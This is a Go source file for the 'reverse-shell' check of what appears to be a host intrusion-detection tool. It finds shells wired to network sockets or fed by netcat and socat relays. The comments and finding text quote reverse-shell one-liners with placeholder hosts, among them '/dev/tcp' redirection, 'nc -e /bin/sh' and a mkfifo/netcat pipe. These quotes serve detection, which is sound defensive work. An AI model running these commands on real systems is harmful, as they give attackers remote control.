// Package reverseshell implements the "reverse-shell" check: a command
// shell or script interpreter whose standard input and output are a
// network connection.
//
// That is what remote control without a login looks like from the inside:
// "bash -i >& /dev/tcp/HOST/PORT 0>&1", "nc -e /bin/sh", a script that
// calls dup2(socket, 0..2) and starts a shell, or a bind shell after
// someone connected to it. The shell needs no file on disk, no listening
// port and no account, so nothing else shows it. SSH never looks like
// this: a login gets a terminal, "ssh host command" gets pipes or Unix
// socket pairs, and those are not network sockets.
package reverseshell

import (
	"errors"
	"fmt"
	"io/fs"
	"os"
	"path"
	"sort"
	"strconv"
	"strings"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/heur"
	"github.com/corvus-gateway/spoor/internal/sysview"
)

func init() { check.Register(Check{}) }

// Check is the "reverse-shell" check.
type Check struct{}

// Meta describes the check.
func (Check) Meta() check.Meta {
	return check.Meta{
		ID:        "reverse-shell",
		Title:     "Shells and interpreters wired to a network connection",
		Attack:    []string{"T1059.004", "T1059", "T1071"},
		Tier:      check.TierQuick,
		NeedsProc: true,
	}
}

const (
	// maxPIDs caps how many PIDs are listed in the evidence.
	maxPIDs = 10
	// maxDepth is how far below a relay tool a shell is looked for
	// ("socat ... SYSTEM:" starts "sh -c", which starts the shell).
	maxDepth = 3
	// ephemeralFrom is where the kernel's default range of ports for
	// outgoing connections starts.
	ephemeralFrom = 32768
)

// conn is a connected network socket and the tables it was found in.
type conn struct {
	sock   sysview.Socket
	tables *nsTables
}

// stdio is what the first three descriptors of a process are.
type stdio struct {
	links [3]string
	conns [3]*conn
	id    [3]string // identity of the connection, "" when none
}

// hit is one process to report.
type hit struct {
	p      *sysview.Process
	sev    check.Severity
	kind   progKind
	name   string   // interpreter name, or the program's file name
	from   codeFrom // for shells and interpreters
	script string
	// missing: the script file named on the command line was not found.
	missing bool
	copyOf  string // the shell this program file is a copy of
	c       conn
	fds     string // "0, 1, 2"
	outOnly bool   // only output goes to the connection
	// relay rule: sh is the shell the relay tool p feeds.
	sh *sysview.Process
}

// item is one finding with every process showing it.
type item struct {
	f     check.Finding
	procs []*sysview.Process
}

type run struct {
	ctx    *check.Context
	byPID  map[int]*sysview.Process
	kids   map[int][]*sysview.Process
	io     map[int]*stdio
	cont   *sysview.Containers
	res    *resolver
	copies *shellCopies
	items  map[string]*item
	live   []*sysview.Process
}

// Run looks at the standard input and output of every process.
func (Check) Run(ctx *check.Context) ([]check.Finding, error) {
	if ctx.Proc == nil {
		return nil, nil
	}
	procs, err := ctx.Proc.Processes()
	if err != nil {
		return nil, fmt.Errorf("list processes: %w", err)
	}
	r := &run{ctx: ctx, byPID: map[int]*sysview.Process{}, kids: map[int][]*sysview.Process{}, io: map[int]*stdio{},
		res: newResolver(ctx), copies: &shellCopies{ctx: ctx}, items: map[string]*item{}}
	r.cont = ctx.Proc.Containers(ctx.Root)
	self := 0
	if ctx.Proc.Path() == "/proc" {
		self = os.Getpid()
	}
	unreadable := 0
	for i, p := range procs {
		if i%256 == 0 && ctx.Err() != nil {
			return nil, ctx.Err()
		}
		if p.State == "Z" || (p.Exe == "" && len(p.Cmdline) == 0) || p.PID == self {
			continue
		}
		io, err := r.readStdio(p.PID)
		if err != nil {
			if !errors.Is(err, fs.ErrNotExist) {
				unreadable++
			}
			continue
		}
		r.byPID[p.PID] = p
		r.kids[p.PPID] = append(r.kids[p.PPID], p)
		r.io[p.PID] = io
		r.live = append(r.live, p)
	}
	if unreadable > 0 {
		ctx.Note("reverse-shell: could not read the open files of %d processes, so they were not checked (spoor needs root outside a container to see all processes)", unreadable)
	}

	// 1. A connection as standard input or output. Processes that share
	// one connection (a shell and what it started) make one finding,
	// named after the worst of them.
	byConn := map[string][]hit{}
	var order []string
	reported := map[int]bool{}
	for _, p := range r.live {
		h, ok := r.grade(p)
		if !ok {
			continue
		}
		id := r.connID(p, h)
		if _, seen := byConn[id]; !seen {
			order = append(order, id)
		}
		byConn[id] = append(byConn[id], h)
		reported[p.PID] = true
	}
	for _, id := range order {
		hs := byConn[id]
		sort.SliceStable(hs, func(i, j int) bool {
			if hs[i].sev != hs[j].sev {
				return hs[i].sev > hs[j].sev
			}
			if hs[i].p.StartTicks != hs[j].p.StartTicks {
				return hs[i].p.StartTicks < hs[j].p.StartTicks
			}
			return hs[i].p.PID < hs[j].p.PID
		})
		f := r.finding(hs[0])
		for _, h := range hs {
			r.add(h.p, f)
		}
	}

	// 2. A relay tool (netcat, socat, telnet) that holds a connection and
	// passes it to a shell through a pipe, a FIFO or a terminal.
	for _, p := range r.live {
		if ctx.Err() != nil {
			break
		}
		if !relay(p) {
			continue
		}
		if h, ok := r.relayed(p, reported); ok {
			f := r.relayFinding(h)
			r.add(p, f)
			r.add(h.sh, f)
		}
	}
	return r.findings(), ctx.Err()
}

// readStdio reads what descriptors 0, 1 and 2 of pid are.
func (r *run) readStdio(pid int) (*stdio, error) {
	dir := r.ctx.Proc.File(strconv.Itoa(pid)+"/fd") + "/"
	io := &stdio{}
	var firstErr error
	for i := 0; i < 3; i++ {
		l, err := os.Readlink(dir + strconv.Itoa(i))
		if err != nil {
			// A closed descriptor is "not exist" too; only a table
			// that cannot be read at all is an error.
			if !errors.Is(err, fs.ErrNotExist) && firstErr == nil {
				firstErr = err
			}
			continue
		}
		io.links[i] = l
		ino, ok := socketInode(l)
		if !ok {
			continue
		}
		s, kind, t := r.res.lookup(pid, ino)
		if kind != sockInet || !connected(s) {
			continue
		}
		io.conns[i] = &conn{sock: s, tables: t}
		io.id[i] = fmt.Sprintf("%p/%d", t, ino)
	}
	if firstErr != nil {
		return nil, firstErr
	}
	if _, err := os.Stat(r.ctx.Proc.File(strconv.Itoa(pid))); err != nil {
		return nil, err
	}
	return io, nil
}

// connID identifies the connection of a hit.
func (r *run) connID(p *sysview.Process, h hit) string {
	io := r.io[p.PID]
	for i := 0; i < 3; i++ {
		if io.conns[i] != nil && io.conns[i].sock.Inode == h.c.sock.Inode {
			return io.id[i]
		}
	}
	return "pid/" + strconv.Itoa(p.PID)
}

// grade decides whether process p, by its standard input and output, is
// something to report.
func (r *run) grade(p *sysview.Process) (hit, bool) {
	io := r.io[p.PID]
	in := io.conns[0] != nil
	out := io.conns[1] != nil || io.conns[2] != nil
	if !in && !out {
		return hit{}, false
	}
	h := hit{p: p, outOnly: !in}
	var fds []string
	for i := 2; i >= 0; i-- {
		if io.conns[i] != nil {
			h.c = *io.conns[i] // ends with descriptor 0 when it has one
			fds = append([]string{strconv.Itoa(i)}, fds...)
		}
	}
	h.fds = strings.Join(fds, ", ")
	h.kind, h.name = program(p)
	foreign := r.cont.Foreign(p.PID)

	if h.kind == progOther {
		// Any other program must both read from and write to the
		// connection to be looked at: that is an inetd-style service or
		// a remote-control program, and only its origin tells them apart.
		if !in || !out {
			return hit{}, false
		}
		if isBusybox(path.Base(p.Exe)) {
			// One file for a shell, netcat, telnetd, httpd, ...; the name
			// it shows is the process's own claim.
			h.sev = check.Review
			return h, true
		}
		if foreign {
			return hit{}, false // the container's packages are not known
		}
		known := r.ctx.Pkg.Known()
		if known && !p.ExeDeleted && r.ctx.Pkg.Owned(p.Exe) {
			return hit{}, false
		}
		if c := r.copies.match(p.PID); c != "" {
			h.kind, h.name, h.copyOf = progShell, path.Base(c), c
		} else if known && p.Exe != "" && !r.ctx.Pkg.Owned(p.Exe) {
			h.sev = check.Review
			return h, true
		} else {
			return hit{}, false
		}
	}

	h.from, h.script = source(h.name, argvOf(p))
	if h.from == codeScript {
		h.script, h.missing = r.scriptPath(p, h.script)
	}
	switch {
	case !in:
		h.sev = check.Review
	case h.from != codeScript:
		h.sev = check.Suspicious
	case heur.IsTempPath(h.script) || heur.IsHiddenPath(h.script):
		h.sev = check.Suspicious
	default:
		h.sev = check.Review
	}
	return h, true
}

// scriptPath makes the script argument s of p absolute and says whether
// the file is missing, as p sees it.
func (r *run) scriptPath(p *sysview.Process, s string) (string, bool) {
	if !strings.HasPrefix(s, "/") {
		if p.Cwd == "" {
			return s, false
		}
		s = path.Join(p.Cwd, s)
	}
	s = path.Clean(s)
	root := r.ctx.Root
	if r.cont.OwnMounts(p.PID) {
		root = r.ctx.Proc.ProcRoot(p.PID)
	}
	st, err := root.Stat(s)
	return s, err != nil || !st.Mode().IsRegular()
}

// relayed looks for the shell that relay tool p passes a connection to:
// a shell it started (ncat -e, socat EXEC:/SYSTEM:), or one it is piped to
// ("mkfifo f; cat f | sh -i 2>&1 | nc HOST PORT > f"). Only a shell that
// takes its commands from that side counts; one that runs a script file
// is a service's handler.
func (r *run) relayed(p *sysview.Process, reported map[int]bool) (hit, bool) {
	var best *sysview.Process
	bestSev := check.Info
	consider := func(s *sysview.Process) {
		if s.PID == p.PID || reported[s.PID] {
			return
		}
		kind, name := program(s)
		if kind == progOther {
			return
		}
		sev := check.Review
		switch from, _ := source(name, argvOf(s)); from {
		case codeScript:
			return
		case codeStdin:
			sev = check.Suspicious
		}
		if sev > bestSev {
			best, bestSev = s, sev
		}
	}
	var walk func(pid, depth int)
	walk = func(pid, depth int) {
		for _, k := range r.kids[pid] {
			consider(k)
			if depth < maxDepth {
				walk(k.PID, depth+1)
			}
		}
	}
	walk(p.PID, 1)
	mine := r.io[p.PID]
	if r.pipe(p.PID, 0, mine.links[0]) || r.pipe(p.PID, 1, mine.links[1]) {
		for _, o := range r.live {
			pid, io := o.PID, r.io[o.PID]
			if pid == p.PID || !r.pipe(pid, 0, io.links[0]) {
				continue // the shell's commands must come through a pipe
			}
			if (io.links[1] != "" && io.links[1] == mine.links[0] && r.pipe(pid, 1, io.links[1])) ||
				(io.links[0] == mine.links[1] && r.pipe(p.PID, 1, mine.links[1])) {
				consider(o)
			}
		}
	}
	if best == nil {
		return hit{}, false
	}
	conns := r.res.inetSockets(p.PID)
	if len(conns) == 0 {
		return hit{}, false
	}
	c := conns[0]
	for _, x := range conns {
		if !x.sock.Remote.Addr().IsLoopback() {
			c = x
			break
		}
	}
	return hit{p: p, sh: best, sev: bestSev, c: c, name: path.Base(p.Exe)}, true
}

// pipe reports whether descriptor fd of pid, whose link is l, is a pipe or
// a FIFO.
func (r *run) pipe(pid, fd int, l string) bool {
	if strings.HasPrefix(l, "pipe:[") {
		return true
	}
	if !strings.HasPrefix(l, "/") || strings.HasPrefix(l, "/dev/") {
		return false
	}
	st, err := os.Stat(r.ctx.Proc.File(fmt.Sprintf("%d/fd/%d", pid, fd)))
	return err == nil && st.Mode()&os.ModeNamedPipe != 0
}

// add records process p under a finding, aggregating by key.
func (r *run) add(p *sysview.Process, f check.Finding) {
	it := r.items[f.Key]
	if it == nil {
		it = &item{f: f}
		r.items[f.Key] = it
	}
	for _, o := range it.procs {
		if o.PID == p.PID {
			return
		}
	}
	it.procs = append(it.procs, p)
}

// peer describes the connection of c: its direction, the text for titles
// and the part of the key that stays the same from run to run. A reverse
// shell connects out to a fixed address and port; a bind shell or an
// inetd-style service is connected to on a fixed local port, from a port
// (and often an address) that changes every time.
func peer(c conn) (inbound bool, text, key string) {
	s := c.sock
	proto := strings.TrimSuffix(s.Proto, "6")
	lp, rp := s.Local.Port(), s.Remote.Port()
	if proto == "tcp" {
		inbound = (c.tables != nil && c.tables.listen[lp]) || (lp < ephemeralFrom && rp >= ephemeralFrom)
	} else {
		inbound = lp < ephemeralFrom && rp >= ephemeralFrom
	}
	if inbound {
		return true, fmt.Sprintf("a %s connection from %s to local port %d", strings.ToUpper(proto), s.Remote.Addr(), lp),
			fmt.Sprintf("%s|on|%d", proto, lp)
	}
	return false, fmt.Sprintf("a %s connection to %s", strings.ToUpper(proto), s.Remote), fmt.Sprintf("%s|to|%s", proto, s.Remote)
}

// finding builds the finding of a process whose standard input or output
// is a connection.
func (r *run) finding(h hit) check.Finding {
	p := h.p
	inbound, where, pk := peer(h.c)
	exe := p.Exe
	if exe == "" {
		exe = "(unreadable)"
	}
	f := check.Finding{
		Severity: h.sev,
		Key:      "stdio:" + exe + "|" + pk,
		Path:     p.Exe,
		PID:      p.PID,
		Verify:   verifyCmd(p.PID),
		Evidence: connEvidence(h.c),
	}
	f.Evidence["stdio"] = "descriptors " + h.fds
	if h.from == codeScript && h.kind != progOther {
		f.Evidence["script"] = h.script
		if h.missing {
			f.Evidence["script"] += " (not found now)"
		}
	}
	if h.copyOf != "" {
		f.Evidence["copy_of"] = h.copyOf
	}
	what := "Shell"
	if h.kind == progInterp {
		what = "Interpreter"
	}
	how := "remote logins through SSH never look like this (they get a terminal, pipes or local socket pairs)"
	shape := "a reverse shell (\"bash -i >& /dev/tcp/HOST/PORT 0>&1\", \"nc -e /bin/sh\", a script that hands a socket to a shell)"
	if inbound {
		shape = "a bind shell that someone has connected to"
	}
	switch {
	case h.kind == progOther && isBusybox(path.Base(p.Exe)):
		f.Title = fmt.Sprintf("BusyBox (PID %d, called as %s) has %s as its input and output", p.PID, strconv.Quote(applet(p)), where)
		f.Reason = "BusyBox is one program file for a shell, netcat, telnetd and many other tools, and the name a process shows is its own claim. Its standard input and output are a network connection, which is how a remote shell is wired."
		f.Benign = "A BusyBox service started by inetd for each connection (httpd -i, ftpd, telnetd -i)."
	case h.kind == progOther:
		f.Title = fmt.Sprintf("Program %s (PID %d), which no package installed, has %s as its input and output", exe, p.PID, where)
		f.Reason = "The program reads from and writes to a network connection as its standard input and output, and no installed package owns its file. Remote-control programs are wired this way; so are services that inetd, xinetd or a systemd socket unit start for each connection, but those normally come from a package."
		f.Benign = "A program you installed by hand that inetd, xinetd, tcpserver or a systemd socket unit (Accept=yes) starts for each connection."
	case h.outOnly:
		f.Title = fmt.Sprintf("%s %s (PID %d) sends its output to %s", what, strconv.Quote(h.name), p.PID, where)
		f.Reason = "The standard output or error of this " + strings.ToLower(what) + " is a network connection (its input is not). Whoever is at the other end sees what it prints; half of a remote shell looks like this."
		f.Benign = "A script that writes its output to a remote log or monitoring service with a redirection such as \">/dev/tcp/HOST/PORT\"."
	case h.from == codeScript:
		f.Key += "|" + h.script
		f.Title = fmt.Sprintf("%s %s (PID %d) runs %s with %s as its input", what, strconv.Quote(h.name), p.PID, h.script, where)
		f.Reason = "The standard input of this " + strings.ToLower(what) + " is a network connection, and it runs a script file. That is how inetd, xinetd and systemd socket units run a script for each connection, but a script that reads commands from its input and runs them is a backdoor. Read the script."
		f.Benign = "A monitoring or health-check agent that is a script started for each connection (Checkmk's check_mk_agent, a cluster check for a load balancer)."
		if h.sev == check.Suspicious {
			f.Reason += " The script is in a temporary or hidden directory, where services do not keep their handlers."
			f.Benign = "Very rare: a test of a network service run from a temporary directory."
		}
		f.Verify += "; sudo ls -la " + check.Quote(h.script) + "; sudo head -50 " + check.Quote(h.script)
	default:
		src := "It was started without a script file, so it runs whatever arrives on that connection"
		if h.from == codeInline {
			src = "It was started with code on its command line instead of a script file"
		}
		f.Title = fmt.Sprintf("%s %s (PID %d) is wired to %s", what, strconv.Quote(h.name), p.PID, where)
		f.Reason = fmt.Sprintf("The standard input of this %s is a network connection. %s, with the rights of user ID %d. This is what %s looks like; %s.", strings.ToLower(what), src, p.UID, shape, how)
		f.Benign = "Very rare: a shell that an administrator deliberately attached to a network port for testing (\"nc -l -e\", \"systemd-socket-activate --inetd\")."
	}
	if h.copyOf != "" {
		f.Reason += " The program file is a byte-for-byte copy of the shell " + h.copyOf + " under another name."
	}
	return f
}

// relayFinding builds the finding of a relay tool that feeds a shell.
func (r *run) relayFinding(h hit) check.Finding {
	_, where, pk := peer(h.c)
	f := check.Finding{
		Severity: h.sev,
		Key:      "relay:" + h.p.Exe + "|" + pk,
		Path:     h.p.Exe,
		PID:      h.p.PID,
		Title:    fmt.Sprintf("%s (PID %d) passes %s to the shell %s (PID %d)", h.name, h.p.PID, where, strconv.Quote(path.Base(h.sh.Exe)), h.sh.PID),
		Reason:   "A relay tool holds a network connection, and a shell that it started or is piped to takes its input from it. This is how netcat, socat and telnet are used to build a reverse shell (\"mkfifo f; cat f | sh -i 2>&1 | nc HOST PORT > f\", \"socat TCP:HOST:PORT EXEC:bash,pty\").",
		Verify:   verifyCmd(h.p.PID) + "; " + verifyCmd(h.sh.PID),
		Benign:   "Rare: an administrator piping the output of a few commands to another machine with netcat.",
		Evidence: connEvidence(h.c),
	}
	f.Evidence["shell"] = fmt.Sprintf("PID %d %s", h.sh.PID, commandEvidence(h.sh.Cmdline))
	if h.sev == check.Review {
		f.Reason = "A relay tool holds a network connection and runs a shell command line for it. \"socat ... SYSTEM:\" does this for any command, harmless or not; the command line of the shell says which."
		f.Benign = "A data transfer set up with socat or ncat that runs a fixed command (a backup stream, a port test)."
	}
	return f
}

// findings turns the collected items into findings with evidence.
func (r *run) findings() []check.Finding {
	keys := make([]string, 0, len(r.items))
	for k := range r.items {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	out := make([]check.Finding, 0, len(keys))
	for _, k := range keys {
		it := r.items[k]
		f := it.f
		main := r.byPID[f.PID]
		var pids []string
		for i, p := range it.procs {
			if i < maxPIDs {
				pids = append(pids, strconv.Itoa(p.PID))
			}
		}
		s := strings.Join(pids, ", ")
		if len(it.procs) > maxPIDs {
			s += fmt.Sprintf(" … (%d processes)", len(it.procs))
		}
		ev := f.Evidence
		if ev == nil {
			ev = map[string]string{}
		}
		ev["pids"], ev["uid"] = s, strconv.Itoa(main.UID)
		if c := commandEvidence(main.Cmdline); c != "" {
			ev["command"] = c
		}
		if main.Comm != "" && main.Comm != path.Base(main.Exe) && !shellRe.MatchString(main.Comm) {
			ev["shown_name"] = heur.Truncate(strconv.Quote(main.Comm), 60)
		}
		if main.ExeDeleted {
			ev["program_file"] = "deleted"
		}
		if pp := r.parent(main); pp != "" {
			ev["parent"] = pp
		}
		if r.cont.Foreign(main.PID) {
			ev["container"] = "yes (path inside the container's file system)"
		}
		f.Evidence = ev
		if st, err := os.Stat(r.ctx.Proc.ExeFile(main.PID)); err == nil {
			f.Fingerprint = check.HashString(strconv.FormatInt(st.Size(), 10), st.ModTime().UTC().String())
		}
		out = append(out, f)
	}
	return out
}

// connEvidence describes a connection.
func connEvidence(c conn) map[string]string {
	inbound, _, _ := peer(c)
	dir := "outgoing"
	if inbound {
		dir = "incoming"
	}
	return map[string]string{
		"protocol":  c.sock.Proto,
		"peer":      c.sock.Remote.String(),
		"local":     c.sock.Local.String(),
		"direction": dir,
	}
}

// parent describes the parent process of p.
func (r *run) parent(p *sysview.Process) string {
	if p.PPID <= 0 {
		return ""
	}
	s := "PID " + strconv.Itoa(p.PPID)
	pp := r.byPID[p.PPID]
	if pp == nil {
		if q, err := r.ctx.Proc.Process(p.PPID); err == nil {
			pp = q
		}
	}
	if pp != nil {
		switch {
		case pp.Exe != "":
			s += " " + pp.Exe
		case pp.Comm != "":
			s += " " + strconv.Quote(pp.Comm)
		}
	}
	return s
}

func verifyCmd(pid int) string {
	return fmt.Sprintf("sudo ls -l /proc/%d/exe /proc/%d/fd; sudo cat /proc/%d/cmdline | tr '\\0' ' '; echo; sudo ss -tunp | grep 'pid=%d,'", pid, pid, pid, pid)
}
